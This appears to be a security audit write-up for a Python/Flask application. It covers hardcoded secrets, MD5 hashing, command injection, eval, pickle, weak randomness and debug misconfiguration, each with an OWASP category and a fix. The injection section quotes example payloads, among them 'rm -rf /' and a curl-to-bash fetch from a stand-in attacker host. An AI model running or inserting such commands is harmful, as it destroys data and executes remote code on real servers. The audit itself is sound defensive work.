# Threat Analysis

## 1. Hardcoded Credentials (DB_PASSWORD, AWS key, GitHub PAT)
- **Why dangerous:** Anyone with read access to the repository (or its git history) can extract live credentials and use them to access databases, cloud resources, or source control directly.
- **Exploitation:** An attacker who gains repo access (leaked commit, public repo mistake, insider) greps the codebase or scans commit history for key patterns and immediately has valid credentials.
- **OWASP category:** A07:2021 - Identification and Authentication Failures
- **Fix:** Moved all secrets to environment variables loaded via `os.environ.get()`, with a `.env.example` template and `.env` excluded via `.gitignore`.

## 2. MD5 Password Hashing
- **Why dangerous:** MD5 is cryptographically broken — fast to compute and vulnerable to collision and rainbow-table attacks, making it unsuitable for password storage.
- **Exploitation:** If a password database is leaked, MD5 hashes can be cracked in seconds to minutes using precomputed rainbow tables or GPU brute force.
- **OWASP category:** A02:2021 - Cryptographic Failures
- **Fix:** Replace with a slow, salted hashing algorithm designed for passwords (e.g. bcrypt, scrypt, or Argon2).

## 3. Command Injection (os.system, subprocess shell=True)
- **Why dangerous:** User-supplied input is passed directly into a shell command without sanitization, allowing arbitrary command execution on the host.
- **Exploitation:** An attacker submits input like `; rm -rf /` or `&& curl attacker.com/shell.sh | bash` via the `host` or `domain` parameters to execute arbitrary commands on the server.
- **OWASP category:** A03:2021 - Injection
- **Fix:** Avoid shell invocation entirely; use `subprocess.run([...], shell=False)` with a list of arguments, and validate/allowlist input.

## 4. Use of eval()
- **Why dangerous:** `eval()` executes arbitrary Python code from a string, so any user-controlled input passed to it becomes arbitrary code execution.
- **Exploitation:** An attacker submits a malicious Python expression (e.g. `__import__('os').system('malicious command')`) as the `expr` parameter, gaining full code execution.
- **OWASP category:** A03:2021 - Injection
- **Fix:** Never evaluate user input as code. Use `ast.literal_eval()` if only literal data structures are needed, or a proper expression parser/whitelist.

## 5. Insecure Deserialization (pickle.loads)
- **Why dangerous:** Python's `pickle` module can execute arbitrary code during deserialization; loading untrusted pickled data is equivalent to remote code execution.
- **Exploitation:** An attacker crafts a malicious pickle payload and sends it as the request body; when `pickle.loads()` runs, it executes attacker-controlled code on the server.
- **OWASP category:** A08:2021 - Software and Data Integrity Failures
- **Fix:** Avoid pickle for untrusted data entirely; use a safe serialization format like JSON.

## 6. Weak Random Number Generation (random.random())
- **Why dangerous:** Python's `random` module is not cryptographically secure and is predictable given enough output samples, making it unsuitable for generating security tokens.
- **Exploitation:** An attacker observes generated tokens and, using knowledge of the PRNG algorithm and state, predicts future tokens to hijack sessions or bypass authentication.
- **OWASP category:** A02:2021 - Cryptographic Failures
- **Fix:** Use `secrets.token_hex()` or `secrets.token_urlsafe()`, which are designed for cryptographic use.

## 7. Flask Debug Mode Enabled in Production
- **Why dangerous:** Flask's debug mode exposes the Werkzeug interactive debugger, which allows arbitrary Python code execution directly through the browser if an error is triggered.
- **Exploitation:** An attacker triggers an unhandled exception (e.g. via malformed input) to reach the debugger console, then uses it to execute arbitrary code on the server.
- **OWASP category:** A05:2021 - Security Misconfiguration
- **Fix:** Never run with `debug=True` in production; use environment-based configuration to disable it outside local development.

## 8. Binding to All Interfaces (0.0.0.0)
- **Why dangerous:** Binding to `0.0.0.0` exposes the application on every network interface, including public ones, rather than restricting it to localhost or an internal network.
- **Exploitation:** If the host has a public IP and no firewall rules, the debug-enabled Flask app becomes directly reachable from the internet.
- **OWASP category:** A05:2021 - Security Misconfiguration
- **Fix:** Bind to a specific internal interface (e.g. `127.0.0.1`) in development, and use a proper WSGI server + reverse proxy with firewall rules in production.
